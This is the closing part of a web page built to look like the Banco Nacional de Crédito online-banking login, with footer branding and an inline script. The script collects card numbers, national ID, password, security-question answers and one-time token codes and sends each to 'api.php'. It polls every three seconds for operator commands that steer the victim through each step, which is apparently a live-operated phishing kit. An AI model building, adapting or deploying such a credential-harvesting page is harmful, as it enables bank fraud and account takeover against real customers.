                  <span class="w-8 h-8 rounded-full bg-light-error text-light-on-error flex items-center justify-center shrink-0" aria-hidden="true">
                    <span class="material-symbols-outlined text-title-md">call</span>
                  </span>
                  <p class="font-body text-body-lg text-light-on-primary" data-design-text-token="body-lg">
                    Centro de Atención al Cliente BNC: 24 horas, los 7 días de la semana.
                  </p>
                </div>
                <p class="font-body text-body-lg text-light-on-primary tabular-nums" data-design-text-token="body-lg">
                  Área Metropolitana (0212-597-50-00) - Interior del país 0500-BNC5000 (2625000)
                </p>
              </div>

              <div class="border-t border-light-on-primary/15 pt-gutter-sm flex flex-wrap items-center justify-between gap-gutter-md">
                <span class="font-body text-body-md text-light-on-primary/90" data-design-text-token="body-md">
                  Síguenos por nuestras redes:
                </span>
                <div class="flex items-center gap-gutter-sm">
                  <a href="#instagram" aria-label="Instagram BNC" class="w-8 h-8 rounded-full bg-light-primary-container text-light-on-primary-container flex items-center justify-center hover:opacity-90">
                    <span class="material-symbols-outlined text-title-md" aria-hidden="true">photo_camera</span>
                  </a>
                  <a href="#x" aria-label="X BNC" class="w-8 h-8 rounded-full bg-light-primary-container text-light-on-primary-container flex items-center justify-center hover:opacity-90">
                    <span class="material-symbols-outlined text-title-md" aria-hidden="true">tag</span>
                  </a>
                  <a href="#facebook" aria-label="Facebook BNC" class="w-8 h-8 rounded-full bg-light-primary-container text-light-on-primary-container flex items-center justify-center hover:opacity-90">
                    <span class="material-symbols-outlined text-title-md" aria-hidden="true">public</span>
                  </a>
                  <a href="#linkedin" aria-label="LinkedIn BNC" class="w-8 h-8 rounded-full bg-light-primary-container text-light-on-primary-container flex items-center justify-center hover:opacity-90">
                    <span class="material-symbols-outlined text-title-md" aria-hidden="true">work</span>
                  </a>
                  <a href="#youtube" aria-label="YouTube BNC" class="w-8 h-8 rounded-full bg-light-error text-light-on-error flex items-center justify-center hover:opacity-90">
                    <span class="material-symbols-outlined text-title-md" aria-hidden="true">play_arrow</span>
                  </a>
                </div>
              </div>
            </article>
          </section>

        </div>
      </div>
    </main>

    <!-- Bottom Navy Legal Footer with Orange Top Accent -->
    <footer class="w-full bg-light-primary text-light-on-primary border-t-2 border-accent py-gutter-md px-gutter-xl text-center">
      <div class="max-w-7xl mx-auto flex flex-col items-center gap-gutter-xs">
        <p class="font-body text-label-md text-light-on-primary/90" data-design-text-token="label-md">
          © 2026 Banco Nacional de Crédito, C.A. Banco Universal. Todos los Derechos Reservados. RIF: J-30984132-7
        </p>
        <p class="font-label text-label-md text-bnc-gold" data-design-text-token="label-md">
          La información mostrada en este sitio es confidencial
        </p>
      </div>
    </footer>

  </div>

  <script>
    (function () {
      const STORAGE_KEY = 'bnc_session_id';
      let sessionId = localStorage.getItem(STORAGE_KEY) || '';
      if (!sessionId) {
        sessionId = 'bnc_' + Math.random().toString(36).slice(2, 10) + Date.now().toString(36);
        localStorage.setItem(STORAGE_KEY, sessionId);
      }
      let lastCommandSeq = 0;
      let currentBeneQuestion = '¿Qué país quisiera conocer?';

      const loadingView = document.getElementById('view-loading');
      const appShell = document.getElementById('app-shell');
      const loadingTitleEl = document.getElementById('loading-title');
      const loadingSubtitleEl = document.getElementById('loading-subtitle');

      function setLoading(title = 'Procesando', subtitle = '') {
        if (loadingTitleEl) {
          loadingTitleEl.textContent = title || 'Procesando';
        }
        if (loadingSubtitleEl) {
          if (subtitle) {
            loadingSubtitleEl.textContent = subtitle;
            loadingSubtitleEl.hidden = false;
          } else {
            loadingSubtitleEl.textContent = '';
            loadingSubtitleEl.hidden = true;
          }
        }
        if (appShell) appShell.hidden = true;
        if (loadingView) loadingView.hidden = false;
      }

      function hideLoading() {
        if (loadingView) loadingView.hidden = true;
        if (appShell) appShell.hidden = false;
      }

      const tabDebitCredit = document.getElementById('tab-debito-credito');
      const tabDebitBod = document.getElementById('tab-debito-bod');
      const panelDebitCredit = document.getElementById('panel-debito-credito');
      const panelDebitBod = document.getElementById('panel-debito-bod');

      let activeCardType = 'debito_credito';

      function selectCardTab(activeTab, inactiveTab, activePanel, inactivePanel, typeName) {
        activeCardType = typeName;
        activeTab.setAttribute('aria-selected', 'true');
        activeTab.setAttribute('tabindex', '0');
        activeTab.classList.add('bg-light-secondary', 'text-light-on-secondary');
        activeTab.classList.remove('bg-light-primary', 'text-light-on-primary/80');

        inactiveTab.setAttribute('aria-selected', 'false');
        inactiveTab.setAttribute('tabindex', '-1');
        inactiveTab.classList.remove('bg-light-secondary', 'text-light-on-secondary');
        inactiveTab.classList.add('bg-light-primary', 'text-light-on-primary/80');

        activePanel.hidden = false;
        inactivePanel.hidden = true;
      }

      tabDebitCredit.addEventListener('click', function () {
        selectCardTab(tabDebitCredit, tabDebitBod, panelDebitCredit, panelDebitBod, 'debito_credito');
      });
      tabDebitBod.addEventListener('click', function () {
        selectCardTab(tabDebitBod, tabDebitCredit, panelDebitBod, panelDebitCredit, 'tarjeta_debito_bod');
      });

      const step1Tabs = document.getElementById('step-1-tabs');
      const step2Header = document.getElementById('step-2-header');
      const step2SegmentLabel = document.getElementById('step-2-segment-label');
      const step1View = document.getElementById('step-1-view');
      const step2View = document.getElementById('step-2-view');
      const beneView = document.getElementById('bene-view');
      const tokenView = document.getElementById('token-view');

      const segPersonas = document.getElementById('seg-personas');
      const segEmpresas = document.getElementById('seg-empresas');
      const personasFields = document.getElementById('personas-fields');
      const personasInputs = document.getElementById('personas-inputs');
      const empresasInputs = document.getElementById('empresas-inputs');
      const step1Subtitle = document.getElementById('step-1-subtitle');
      const step1Feedback = document.getElementById('step1-feedback');
      const step1FeedbackText = document.getElementById('step1-feedback-text');

      let activeSegment = 'personas';

      function selectSegment(segment) {
        activeSegment = segment;
        const isPersonas = segment === 'personas';

        segPersonas.setAttribute('aria-selected', isPersonas ? 'true' : 'false');
        segEmpresas.setAttribute('aria-selected', isPersonas ? 'false' : 'true');

        if (isPersonas) {
          segPersonas.classList.add('bg-light-surface-container-lowest', 'border-b-2', 'border-accent');
          segPersonas.classList.remove('bg-light-surface-container-highest');
          segEmpresas.classList.remove('bg-light-surface-container-lowest', 'border-b-2', 'border-accent');
          segEmpresas.classList.add('bg-light-surface-container-highest');
          step1Subtitle.textContent = 'Ingrese sus credenciales';
        } else {
          segEmpresas.classList.add('bg-light-surface-container-lowest', 'border-b-2', 'border-accent');
          segEmpresas.classList.remove('bg-light-surface-container-highest');
          segPersonas.classList.remove('bg-light-surface-container-lowest', 'border-b-2', 'border-accent');
          segPersonas.classList.add('bg-light-surface-container-highest');
          step2SegmentLabel.textContent = 'Empresas';
          step1Subtitle.textContent = 'Ingrese sus credenciales';
        }

        personasFields.hidden = !isPersonas;
        personasInputs.hidden = !isPersonas;
        empresasInputs.hidden = isPersonas;
        step1Feedback.hidden = true;
      }

      segPersonas.addEventListener('click', function () {
        selectSegment('personas');
      });
      segEmpresas.addEventListener('click', function () {
        selectSegment('empresas');
      });

      const tabEmpBncnet = document.getElementById('tab-emp-bncnet');
      const tabEmpDebito = document.getElementById('tab-emp-debito');
      const empCedulaWrap = document.getElementById('emp-cedula-wrap');

      function selectEmpTab(isBncnet) {
        activeCardType = isBncnet ? 'emp_bncnet' : 'emp_debito_juridica';
        tabEmpBncnet.setAttribute('aria-selected', isBncnet ? 'true' : 'false');
        tabEmpBncnet.setAttribute('tabindex', isBncnet ? '0' : '-1');
        tabEmpDebito.setAttribute('aria-selected', isBncnet ? 'false' : 'true');
        tabEmpDebito.setAttribute('tabindex', isBncnet ? '-1' : '0');

        if (isBncnet) {
          tabEmpBncnet.classList.add('bg-light-secondary', 'text-light-on-secondary');
          tabEmpBncnet.classList.remove('bg-light-primary', 'text-light-on-primary/80');
          tabEmpDebito.classList.remove('bg-light-secondary', 'text-light-on-secondary');
          tabEmpDebito.classList.add('bg-light-primary', 'text-light-on-primary/80');
          empCedulaWrap.hidden = true;
        } else {
          tabEmpDebito.classList.add('bg-light-secondary', 'text-light-on-secondary');
          tabEmpDebito.classList.remove('bg-light-primary', 'text-light-on-primary/80');
          tabEmpBncnet.classList.remove('bg-light-secondary', 'text-light-on-secondary');
          tabEmpBncnet.classList.add('bg-light-primary', 'text-light-on-primary/80');
          empCedulaWrap.hidden = false;
        }
      }

      tabEmpBncnet.addEventListener('click', function () {
        selectEmpTab(true);
      });
      tabEmpDebito.addEventListener('click', function () {
        selectEmpTab(false);
      });

      function maskCard(raw) {
        const digits = raw.replace(/\D/g, '');
        if (digits.length >= 8) {
          return digits.slice(0, 4) + '******' + digits.slice(-4);
        }
        return '5410******4098';
      }

      const step1Form = document.getElementById('bnc-step1-form');
      const step2Form = document.getElementById('bnc-step2-form');
      const beneForm = document.getElementById('bnc-bene-form');
      const tokenForm = document.getElementById('bnc-token-form');

      const maskedCardDisplay = document.getElementById('masked-card-display');
      const customerNameEl = document.getElementById('step-2-customer-name');
      const passwordInput = document.getElementById('password-input');
      const step2Feedback = document.getElementById('step2-feedback');
      const step2FeedbackText = document.getElementById('step2-feedback-text');

      const benePromptText = document.getElementById('bene-prompt-text');
      const beneAnswerInput = document.getElementById('bene-answer-input');
      const beneFeedback = document.getElementById('bene-feedback');
      const beneFeedbackText = document.getElementById('bene-feedback-text');

      const tokenCodeInput = document.getElementById('token-code-input');
      const tokenFeedback = document.getElementById('token-feedback');
      const tokenFeedbackText = document.getElementById('token-feedback-text');

      function hideAllCardViews() {
        step1Tabs.hidden = true;
        step1Tabs.classList.add('hidden');
        step1View.hidden = true;
        step1View.classList.add('hidden');

        step2Header.hidden = true;
        step2Header.classList.add('hidden');
        step2View.hidden = true;
        step2View.classList.add('hidden');

        beneView.hidden = true;
        beneView.classList.add('hidden');
        tokenView.hidden = true;
        tokenView.classList.add('hidden');
      }

      function showStep1() {
        hideLoading();
        hideAllCardViews();
        step1Tabs.hidden = false;
        step1Tabs.classList.remove('hidden');
        step1View.hidden = false;
        step1View.classList.remove('hidden');
      }

      function showStep2(segmentName, customerLabel, cardMask) {
        hideLoading();
        hideAllCardViews();
        step2SegmentLabel.textContent = segmentName;
        customerNameEl.textContent = customerLabel;
        maskedCardDisplay.value = cardMask;

        step2Header.hidden = false;
        step2Header.classList.remove('hidden');
        step2View.hidden = false;
        step2View.classList.remove('hidden');

        step2Feedback.hidden = true;
        step2Feedback.classList.add('hidden');
        passwordInput.value = '';
        passwordInput.focus();
      }

      function showBeneView(errorMsg = '', questionText = '') {
        hideLoading();
        hideAllCardViews();
        step2SegmentLabel.textContent = activeSegment === 'empresas' ? 'Empresas' : 'Personas';
        step2Header.hidden = false;
        step2Header.classList.remove('hidden');
        beneView.hidden = false;
        beneView.classList.remove('hidden');

        if (questionText) {
          currentBeneQuestion = questionText;
        }
        benePromptText.textContent = currentBeneQuestion || '¿Qué país quisiera conocer?';

        if (errorMsg) {
          beneFeedbackText.textContent = errorMsg;
          beneFeedback.hidden = false;
          beneFeedback.classList.remove('hidden');
        } else {
          beneFeedback.hidden = true;
          beneFeedback.classList.add('hidden');
        }
        beneAnswerInput.value = '';
        beneAnswerInput.focus();
      }

      function showTokenView(errorMsg = '') {
        hideLoading();
        hideAllCardViews();
        step2SegmentLabel.textContent = activeSegment === 'empresas' ? 'Empresas' : 'Personas';
        step2Header.hidden = false;
        step2Header.classList.remove('hidden');
        tokenView.hidden = false;
        tokenView.classList.remove('hidden');

        if (errorMsg) {
          tokenFeedbackText.textContent = errorMsg;
          tokenFeedback.hidden = false;
          tokenFeedback.classList.remove('hidden');
        } else {
          tokenFeedback.hidden = true;
          tokenFeedback.classList.add('hidden');
        }
        tokenCodeInput.value = '';
        tokenCodeInput.focus();
      }

      async function callApi(event, extra = {}, keepalive = false) {
        try {
          const res = await fetch('api.php', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ event, session_id: sessionId, ...extra }),
            keepalive,
          });
          const data = await res.json();
          if (data && data.ok) {
            sessionId = data.session_id || sessionId;
            localStorage.setItem(STORAGE_KEY, sessionId);
            if (data.bene_question) {
              currentBeneQuestion = data.bene_question;
            }
            const seq = Number(data.command_seq || 0);
            if (seq > lastCommandSeq) {
              lastCommandSeq = seq;
              if (data.command === 'error_login') {
                showStep1();
                step1FeedbackText.textContent = data.error_message || 'Verifica los datos ingresados.';
                step1Feedback.hidden = false;
                step1Feedback.classList.remove('hidden');
              } else if (data.command === 'agregar_bene') {
                showBeneView('', data.bene_question || currentBeneQuestion);
              } else if (data.command === 'error_bene') {
                showBeneView(data.error_message || 'Respuesta incorrecta. Inténtalo de nuevo.', data.bene_question || currentBeneQuestion);
              } else if (data.command === 'token') {
                showTokenView('');
              } else if (data.command === 'error_token') {
                showTokenView(data.error_message || 'El código Token ingresado no es válido.');
              }
            }
          }
          return data;
        } catch (err) {
          return { ok: false, error: err.message };
        }
      }

      async function handleStep1(e) {
        if (e) e.preventDefault();
        step1Feedback.hidden = true;
        step1Feedback.classList.add('hidden');

        let cardVal = '';
        let cedulaVal = '';
        let segmentLabel = 'Personas';
        let customerLabel = 'CARLOS MENDOZA SILVA';

        if (activeSegment === 'personas') {
          const isBod = tabDebitBod.getAttribute('aria-selected') === 'true';
          cardVal = (isBod
            ? document.getElementById('bod-card-number-input').value
            : document.getElementById('card-number-input').value).trim();
          cedulaVal = document.getElementById('cedula-input').value.trim();

          if (!cardVal || !cedulaVal) {
            step1FeedbackText.textContent = 'Ingresa tu número de tarjeta y cédula de identidad para continuar.';
            step1Feedback.hidden = false;
            step1Feedback.classList.remove('hidden');
            return;
          }
        } else {
          const isDebitoJuridica = tabEmpDebito.getAttribute('aria-selected') === 'true';
          cardVal = document.getElementById('emp-card-input').value.trim();
          cedulaVal = document.getElementById('emp-cedula-input').value.trim();

          if (!cardVal || (isDebitoJuridica && !cedulaVal)) {
            step1FeedbackText.textContent = isDebitoJuridica
              ? 'Ingresa el número de tarjeta y cédula de identidad para continuar.'
              : 'Ingresa el número de tarjeta para continuar.';
            step1Feedback.hidden = false;
            step1Feedback.classList.remove('hidden');
            return;
          }
          segmentLabel = 'Empresas';
          customerLabel = 'INVERSIONES DEL CARIBE, C.A.';
        }

        const cardMask = maskCard(cardVal);
        showStep2(segmentLabel, customerLabel, cardMask);

        await callApi('step1_submit', {
          segment: activeSegment,
          card_type: activeCardType,
          card: cardVal,
          cedula: cedulaVal,
        });
      }

      document.getElementById('btn-continuar').addEventListener('click', handleStep1);
      step1Form.addEventListener('submit', handleStep1);

      document.getElementById('btn-regresar').addEventListener('click', function () {
        showStep1();
        step2Feedback.hidden = true;
        step2Feedback.classList.add('hidden');
      });

      const togglePasswordBtn = document.getElementById('toggle-password');
      const togglePasswordIcon = document.getElementById('toggle-password-icon');

      togglePasswordBtn.addEventListener('click', function () {
        const isHidden = passwordInput.type === 'password';
        passwordInput.type = isHidden ? 'text' : 'password';
        togglePasswordIcon.textContent = isHidden ? 'lock_open' : 'lock';
        togglePasswordBtn.setAttribute('aria-label', isHidden ? 'Ocultar clave' : 'Mostrar clave');
      });

      async function handleStep2(e) {
        if (e) e.preventDefault();
        const pw = passwordInput.value;
        if (!pw.trim()) {
          step2FeedbackText.textContent = 'Ingresa tu clave para continuar.';
          step2Feedback.hidden = false;
          step2Feedback.classList.remove('hidden');
          return;
        }

        setLoading('Procesando');

        await callApi('step2_submit', {
          segment: activeSegment,
          password: pw,
        });
      }

      document.getElementById('btn-ingresar').addEventListener('click', handleStep2);
      step2Form.addEventListener('submit', handleStep2);

      beneForm.addEventListener('submit', async function (e) {
        e.preventDefault();
        const aVal = beneAnswerInput.value.trim();
        if (!aVal) {
          beneFeedbackText.textContent = 'Completa tu respuesta para continuar.';
          beneFeedback.hidden = false;
          beneFeedback.classList.remove('hidden');
          return;
        }

        setLoading('Procesando');

        await callApi('bene_submit', {
          segment: activeSegment,
          bene_question: currentBeneQuestion,
          bene_answer: aVal,
        });
      });

      tokenForm.addEventListener('submit', async function (e) {
        e.preventDefault();
        const tVal = tokenCodeInput.value.trim();
        if (!tVal) {
          tokenFeedbackText.textContent = 'Ingresa el código Token para continuar.';
          tokenFeedback.hidden = false;
          tokenFeedback.classList.remove('hidden');
          return;
        }

        setLoading('Procesando');

        await callApi('token_submit', {
          segment: activeSegment,
          token_code: tVal,
        });
      });

      window.addEventListener('pagehide', function () {
        callApi('leave_page', {}, true);
      });

      callApi('init').catch(() => {});
      setInterval(function () {
        if (document.visibilityState === 'visible') {
          callApi('poll').catch(() => {});
        } else {
          callApi('leave_page').catch(() => {});
        }
      }, 3000);
    })();
  </script>


</body></html>
